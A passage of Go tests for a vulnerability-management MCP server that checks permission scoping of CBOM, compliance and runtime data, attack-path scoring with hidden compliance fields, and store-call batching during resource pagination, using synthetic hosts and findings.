	if hasSSHProtocol(doc) {
		t.Fatalf("cbom minimum-permission leaked compliance SSH components: %+v", doc.Components)
	}
	if hasLoadedComponent(doc) {
		t.Fatalf("cbom minimum-permission leaked loaded library components: %+v", doc.Components)
	}

	templates := evResultMap(t, evRequest(t, s, noRuntime, "resources/templates/list", nil, nil))
	foundTemplate := false
	for _, raw := range asSlice(t, templates["resourceTemplates"]) {
		tpl := asMap(t, raw)
		if tpl["uriTemplate"] == "vulnfrog://crypto/cbom" {
			foundTemplate = true
			if tpl["mimeType"] != compliance.CBOMMediaType {
				t.Fatalf("cbom template mimeType = %v, want %s", tpl["mimeType"], compliance.CBOMMediaType)
			}
			if tpl["description"] != "CycloneDX 1.6 Cryptographic Bill of Materials (CBOM) for authorized fleet evidence." {
				t.Fatalf("cbom template description = %v", tpl["description"])
			}
		}
	}
	if !foundTemplate {
		t.Fatalf("cbom template missing for authorized principal: %+v", templates)
	}

	caseToken := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_cbom", "wkp_cbom_case", "", models.WakeupDelegatorDeclarative, "", "")
	evExpectError(t, evRequest(t, s, caseToken, "resources/read",
		map[string]any{"uri": "vulnfrog://crypto/cbom"}, nil), errCodeForbidden, caseTokenForbiddenMessage)
}

func seedComplianceProjectionHost(t *testing.T, st store.Store, hostID, hostname string, extraUID0 []string) models.Host {
	t.Helper()
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)
	host := models.Host{
		ID: hostID, WorkspaceID: ws, Hostname: hostname, OS: "linux", Distro: "ubuntu",
		Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("UpsertHost: %v", err)
	}
	snap := models.Snapshot{
		ID: "snap_" + hostID, WorkspaceID: ws, HostID: host.ID, CollectedAt: now, CreatedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: host.Hostname, OS: "linux"},
			Ports: []models.ListeningSocket{{
				Protocol: "tcp", BindAddress: "0.0.0.0", Port: 6379, Process: "redis-server", Public: true,
			}},
			Firewall: models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow"},
			Packages: []models.PackageInfo{{
				Name: "redis-server", Version: "7.0.15", Arch: "amd64", Ecosystem: "Ubuntu", Manager: "dpkg",
			}},
			Compliance: &models.CompliancePosture{FIPSEnabled: true, ExtraUID0Accounts: append([]string(nil), extraUID0...)},
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("CreateSnapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("UpsertHost latest: %v", err)
	}
	finding := models.Finding{
		ID: "fnd_" + hostID, WorkspaceID: ws, HostID: host.ID, Hostname: host.Hostname,
		Fingerprint: "fnd_" + hostID, RuleID: analyzer.RuleCVEPackage, Category: models.CategoryCVE,
		Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
		Title: "Vulnerable redis-server", Description: "A public service runs a vulnerable package.",
		Remediation: "Upgrade redis-server.", Service: "redis-server", Port: 6379,
		CVEIDs:      []string{"CVE-2024-3094"},
		Evidence:    map[string]any{"package": "redis-server", "version": "7.0.15", "arch": "amd64", "exposed": true},
		FirstSeenAt: now, LastSeenAt: now,
	}
	if _, err := st.ReplaceHostFindings(ctx, ws, host.ID, []models.Finding{finding}, now); err != nil {
		t.Fatalf("ReplaceHostFindings: %v", err)
	}
	return host
}

func mcpPathScoreList(t *testing.T, raw any) []float64 {
	t.Helper()
	items, ok := raw.([]any)
	if !ok {
		t.Fatalf("paths value = %T, want []any", raw)
	}
	scores := make([]float64, 0, len(items))
	for _, item := range items {
		path := asMap(t, item)
		score, ok := path["score"].(float64)
		if !ok {
			t.Fatalf("path missing numeric score: %+v", path)
		}
		scores = append(scores, score)
	}
	sort.Float64s(scores)
	return scores
}

func assertEqualPathScores(t *testing.T, label string, want, got []float64) {
	t.Helper()
	if len(want) == 0 {
		t.Fatalf("%s returned no attack paths", label)
	}
	if len(got) != len(want) {
		t.Fatalf("%s path count = %d, want %d (want=%v got=%v)", label, len(got), len(want), want, got)
	}
	for i := range want {
		if got[i] != want[i] {
			t.Fatalf("%s path scores = %v, want %v", label, got, want)
		}
	}
}

func assertPathScoreDelta(t *testing.T, label string, without, with []float64, delta float64) {
	t.Helper()
	if len(without) == 0 {
		t.Fatalf("%s returned no attack paths", label)
	}
	if len(with) != len(without) {
		t.Fatalf("%s path count with compliance:read = %d, want %d", label, len(with), len(without))
	}
	for i := range without {
		if with[i] != without[i]+delta {
			t.Fatalf("%s path scores = %v, want %v (+%v hidden compliance amplifier)", label, with, without, delta)
		}
	}
}

func assertNoHiddenComplianceLeak(t *testing.T, label string, value any) {
	t.Helper()
	raw, err := json.Marshal(value)
	if err != nil {
		t.Fatalf("%s marshal: %v", label, err)
	}
	text := strings.ToLower(string(raw))
	for _, needle := range []string{"extrauid0accounts", "extra_uid0_accounts", "backdoor"} {
		if strings.Contains(text, needle) {
			t.Fatalf("%s leaked hidden compliance field %q: %s", label, needle, raw)
		}
	}
}

func TestHiddenComplianceDoesNotAffectMCPScores(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	plain := seedComplianceProjectionHost(t, st, "hst_comp_plain", "comp-plain", nil)
	hidden := seedComplianceProjectionHost(t, st, "hst_comp_hidden", "comp-hidden", []string{"backdoor"})

	noCompliance := createKey(t, a, "no-compliance", models.PermHostsRead, models.PermFindingsRead)
	withCompliance := createKey(t, a, "with-compliance", models.PermHostsRead, models.PermFindingsRead, models.PermComplianceRead)

	explainRisk := func(token, hostID string) map[string]any {
		result, text, isErr := callTool(t, s, token, "explain_host_risk", map[string]any{"host_id": hostID})
		if isErr {
			t.Fatalf("explain_host_risk %s error: %s", hostID, text)
		}
		return result
	}
	readRisk := func(token, hostID string) map[string]any {
		return readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
			map[string]any{"uri": "vulnfrog://hosts/" + hostID + "/risk"}, nil)))
	}
	attackPaths := func(token, hostID string) map[string]any {
		result, text, isErr := callTool(t, s, token, "get_attack_paths", map[string]any{"host_id": hostID})
		if isErr {
			t.Fatalf("get_attack_paths %s error: %s", hostID, text)
		}
		return result
	}

	cases := []struct {
		name  string
		get   func(token, hostID string) map[string]any
		paths string
	}{
		{"host risk resource", readRisk, "attack_paths"},
		{"explain_host_risk", explainRisk, "attack_paths"},
		{"get_attack_paths", attackPaths, "paths"},
	}
	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			plainNo := tc.get(noCompliance, plain.ID)
			hiddenNo := tc.get(noCompliance, hidden.ID)
			assertNoHiddenComplianceLeak(t, tc.name+" plain host without compliance:read", plainNo)
			assertNoHiddenComplianceLeak(t, tc.name+" hidden host without compliance:read", hiddenNo)
			plainNoScores := mcpPathScoreList(t, plainNo[tc.paths])
			hiddenNoScores := mcpPathScoreList(t, hiddenNo[tc.paths])
			assertEqualPathScores(t, tc.name+" without compliance:read", plainNoScores, hiddenNoScores)
			if _, ok := plainNo["posture_score"]; ok {
				if plainNo["posture_score"] != hiddenNo["posture_score"] || plainNo["risk_level"] != hiddenNo["risk_level"] {
					t.Fatalf("%s host risk changed on hidden compliance: plain=%v hidden=%v", tc.name, plainNo, hiddenNo)
				}
			}

			plainWith := tc.get(withCompliance, plain.ID)
			hiddenWith := tc.get(withCompliance, hidden.ID)
			plainWithScores := mcpPathScoreList(t, plainWith[tc.paths])
			hiddenWithScores := mcpPathScoreList(t, hiddenWith[tc.paths])
			assertPathScoreDelta(t, tc.name+" with compliance:read", plainWithScores, hiddenWithScores, 10)
		})
	}
}

type caseVisibilityCountingStore struct {
	store.Store
	nonEmptyCaseBatches   int
	findingCategoryCalls  int
	listCaseFindings      int
	listCaseFindingsByIDs int
	getFindingCalls       int
	getFindingsByIDsCalls int
}

func (c *caseVisibilityCountingStore) ListCases(ctx context.Context, workspaceID string, filter store.CaseFilter) ([]models.Case, error) {
	batch, err := c.Store.ListCases(ctx, workspaceID, filter)
	if err == nil && len(batch) > 0 {
		c.nonEmptyCaseBatches++
	}
	return batch, err
}

func (c *caseVisibilityCountingStore) ListCaseFindingCategories(ctx context.Context, workspaceID string, caseIDs []string) (map[string][]store.CaseFindingCategory, error) {
	c.findingCategoryCalls++
	return c.Store.ListCaseFindingCategories(ctx, workspaceID, caseIDs)
}

func (c *caseVisibilityCountingStore) ListCaseFindings(ctx context.Context, workspaceID, caseID string, activeOnly bool) ([]models.CaseFinding, error) {
	c.listCaseFindings++
	return c.Store.ListCaseFindings(ctx, workspaceID, caseID, activeOnly)
}

func (c *caseVisibilityCountingStore) ListCaseFindingsByCaseIDs(ctx context.Context, workspaceID string, caseIDs []string, activeOnly bool) (map[string][]models.CaseFinding, error) {
	c.listCaseFindingsByIDs++
	return c.Store.ListCaseFindingsByCaseIDs(ctx, workspaceID, caseIDs, activeOnly)
}

func (c *caseVisibilityCountingStore) GetFinding(ctx context.Context, workspaceID, findingID string) (*models.Finding, error) {
	c.getFindingCalls++
	return c.Store.GetFinding(ctx, workspaceID, findingID)
}

func (c *caseVisibilityCountingStore) GetFindingsByIDs(ctx context.Context, workspaceID string, findingIDs []string) (map[string]models.Finding, error) {
	c.getFindingsByIDsCalls++
	return c.Store.GetFindingsByIDs(ctx, workspaceID, findingIDs)
}

func TestResourceListCaseVisibilityBatchesPerRawPage(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	const caseCount = 30
	const findingsPerCase = 4
	caseIDs := make([]string, 0, caseCount)
	findings := make(map[string][]models.Finding, caseCount)
	for i := 0; i < caseCount; i++ {
		id := fmt.Sprintf("case_vis_%02d", i)
		caseIDs = append(caseIDs, id)
		findingList := make([]models.Finding, 0, findingsPerCase)
		for j := 0; j < findingsPerCase; j++ {
			findingList = append(findingList, models.Finding{
				ID:       fmt.Sprintf("fnd_vis_%02d_%d", i, j),
				Category: models.CategoryExposure,
				Severity: models.SeverityHigh,
			})
		}
		findings[id] = findingList
	}
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_vis", caseIDs, findings)
	counting := &caseVisibilityCountingStore{Store: st}
	s.store = counting
	token := createKey(t, a, "case-visibility-reader", models.PermFindingsRead)

	seen := map[string]bool{}
	cursor := ""
	pages := 0
	for {
		params := map[string]any{"limit": 25}
		if cursor != "" {
			params["cursor"] = cursor
		}
		page := evResultMap(t, evRequest(t, s, token, "resources/list", params, nil))
		for _, raw := range asSlice(t, page["resources"]) {
			uri := asMap(t, raw)["uri"].(string)
			if seen[uri] {
				t.Fatalf("duplicate resource %q across pages", uri)
			}
			seen[uri] = true
		}
		pages++
		cursor, _ = page["nextCursor"].(string)
		if cursor == "" {
			break
		}
		if pages > 20 {
			t.Fatalf("pagination did not terminate after %d pages (seen=%d)", pages, len(seen))
		}
	}
	if len(seen) != caseCount*2 {
		t.Fatalf("resources listed = %d, want %d", len(seen), caseCount*2)
	}
	if counting.nonEmptyCaseBatches < 2 {
		t.Fatalf("non-empty ListCases batches = %d, want at least 2 raw pages", counting.nonEmptyCaseBatches)
	}
	if counting.findingCategoryCalls != counting.nonEmptyCaseBatches {
		t.Fatalf("ListCaseFindingCategories calls = %d, want once per raw ListCases page (%d)", counting.findingCategoryCalls, counting.nonEmptyCaseBatches)
	}
	if counting.listCaseFindings != 0 || counting.listCaseFindingsByIDs != 0 || counting.getFindingCalls != 0 || counting.getFindingsByIDsCalls != 0 {
		t.Fatalf("per-case projection calls: ListCaseFindings=%d ListCaseFindingsByCaseIDs=%d GetFinding=%d GetFindingsByIDs=%d, want 0",
			counting.listCaseFindings, counting.listCaseFindingsByIDs, counting.getFindingCalls, counting.getFindingsByIDsCalls)
	}
}

type countingLogStore struct {
	logstore.LogStore
	queries   int
	lastQuery models.LogQuery
}

func (c *countingLogStore) Query(ctx context.Context, workspaceID string, q models.LogQuery) (models.LogQueryResult, error) {
	c.queries++
	c.lastQuery = q
	return c.LogStore.Query(ctx, workspaceID, q)
}

func TestHostRiskResourceAndToolSkipRuntimeQueriesWithoutPermission(t *testing.T) {
	t.Parallel()
	rawLogStore, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = rawLogStore.Close() })
	ls := &countingLogStore{LogStore: rawLogStore}
	s, st, a := newTestServerWithLogStore(t, ls)
	host := seedRuntimeProjectionFixture(t, st, rawLogStore)
	ls.queries = 0
	ls.lastQuery = models.LogQuery{}

	noRuntime := createKey(t, a, "risk-no-runtime", models.PermHostsRead, models.PermFindingsRead)
	withRuntime := createKey(t, a, "risk-with-runtime", models.PermHostsRead, models.PermFindingsRead, models.PermRuntimeRead)

	result := readResourceContent(t, evResultMap(t, evRequest(t, s, noRuntime, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/" + host.ID + "/risk"}, nil)))
	assertNoRuntimeReachabilityUnknown(t, result, "host risk resource without runtime")
	if ls.queries != 0 {
		t.Fatalf("host risk resource without runtime:read performed %d logStore.Query calls, want 0", ls.queries)
	}
	_, text, isErr := callTool(t, s, noRuntime, "explain_host_risk", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("explain_host_risk without runtime:read error: %s", text)
	}
	if ls.queries != 0 {
		t.Fatalf("explain_host_risk without runtime:read performed %d logStore.Query calls, want 0", ls.queries)
	}

	result = readResourceContent(t, evResultMap(t, evRequest(t, s, withRuntime, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/" + host.ID + "/risk"}, nil)))
	if ls.queries == 0 || ls.lastQuery.Source != "ebpf" {
		t.Fatalf("host risk resource with runtime:read queries=%d lastSource=%q, want ebpf query", ls.queries, ls.lastQuery.Source)
	}
	assertRuntimeReachabilityPreserved(t, result, "host risk resource with runtime")
	ls.queries = 0
	_, text, isErr = callTool(t, s, withRuntime, "explain_host_risk", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("explain_host_risk with runtime:read error: %s", text)
	}
	if ls.queries == 0 || ls.lastQuery.Source != "ebpf" {
		t.Fatalf("explain_host_risk with runtime:read queries=%d lastSource=%q, want ebpf query", ls.queries, ls.lastQuery.Source)
	}
}

type complianceReadCountingStore struct {
	store.Store
	listFindingsCalls int
	lastFindingFilter store.FindingFilter
	snapshotCalls     int
}

func (c *complianceReadCountingStore) ListFindings(ctx context.Context, workspaceID string, filter store.FindingFilter) ([]models.Finding, error) {
	c.listFindingsCalls++
	c.lastFindingFilter = filter
	return c.Store.ListFindings(ctx, workspaceID, filter)
}

func (c *complianceReadCountingStore) GetLatestSnapshot(ctx context.Context, workspaceID, hostID string) (*models.Snapshot, error) {
	c.snapshotCalls++
	return c.Store.GetLatestSnapshot(ctx, workspaceID, hostID)
}

func (c *complianceReadCountingStore) GetLatestSnapshots(ctx context.Context, workspaceID string, hostIDs []string) (map[string]*models.Snapshot, error) {
	c.snapshotCalls++
	return c.Store.GetLatestSnapshots(ctx, workspaceID, hostIDs)
}

func (c *complianceReadCountingStore) ListHostSnapshots(ctx context.Context, workspaceID, hostID string, limit int) ([]models.Snapshot, error) {
	c.snapshotCalls++
	return c.Store.ListHostSnapshots(ctx, workspaceID, hostID, limit)
}

func TestComplianceSummaryTagFilterPushdown(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	ws := models.DefaultWorkspaceID
	prod := seedComplianceProjectionHost(t, st, "hst_compliance_tag_prod", "comp-tag-prod", nil)
	dev := seedComplianceProjectionHost(t, st, "hst_compliance_tag_dev", "comp-tag-dev", nil)
	now := time.Now().UTC()
	if _, err := st.SetHostTags(ctx, ws, prod.ID, map[string]string{"env": "prod"}, now); err != nil {
		t.Fatalf("SetHostTags(prod): %v", err)
	}
	if _, err := st.SetHostTags(ctx, ws, dev.ID, map[string]string{"env": "dev"}, now); err != nil {
		t.Fatalf("SetHostTags(dev): %v", err)
	}
	counting := &complianceReadCountingStore{Store: st}
	s.store = counting
	token := createKey(t, a, "compliance-tagger", models.PermComplianceRead)

	noMatch, text, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{
		"tags": map[string]string{"env": "staging"},
	})
	if isErr {
		t.Fatalf("get_compliance_summary zero-match tags error: %s", text)
	}
	if counting.listFindingsCalls != 0 {
		t.Fatalf("get_compliance_summary zero-match tags performed %d ListFindings calls, want 0", counting.listFindingsCalls)
	}
	if counting.snapshotCalls != 0 {
		t.Fatalf("get_compliance_summary zero-match tags performed %d snapshot calls, want 0", counting.snapshotCalls)
	}
	if noMatch["total_hosts"] != float64(0) {
		t.Fatalf("get_compliance_summary zero-match tags total_hosts = %v, want 0", noMatch["total_hosts"])
	}

	counting.listFindingsCalls = 0
	counting.snapshotCalls = 0
	counting.lastFindingFilter = store.FindingFilter{}
	matched, text, isErr := callTool(t, s, token, "get_compliance_summary", map[string]any{
		"tags": map[string]string{"env": "prod"},
	})
	if isErr {
		t.Fatalf("get_compliance_summary matching tags error: %s", text)
	}
	if counting.listFindingsCalls != 1 {
		t.Fatalf("get_compliance_summary matching tags ListFindings calls = %d, want 1", counting.listFindingsCalls)
	}
	if len(counting.lastFindingFilter.HostIDs) != 1 || counting.lastFindingFilter.HostIDs[0] != prod.ID {
		t.Fatalf("ListFindings HostIDs = %v, want [%s]", counting.lastFindingFilter.HostIDs, prod.ID)
	}
	if counting.snapshotCalls != 1 {
		t.Fatalf("get_compliance_summary matching tags snapshot calls = %d, want 1", counting.snapshotCalls)
	}
	if matched["total_hosts"] != float64(1) {
		t.Fatalf("get_compliance_summary matching tags total_hosts = %v, want 1", matched["total_hosts"])
	}
}
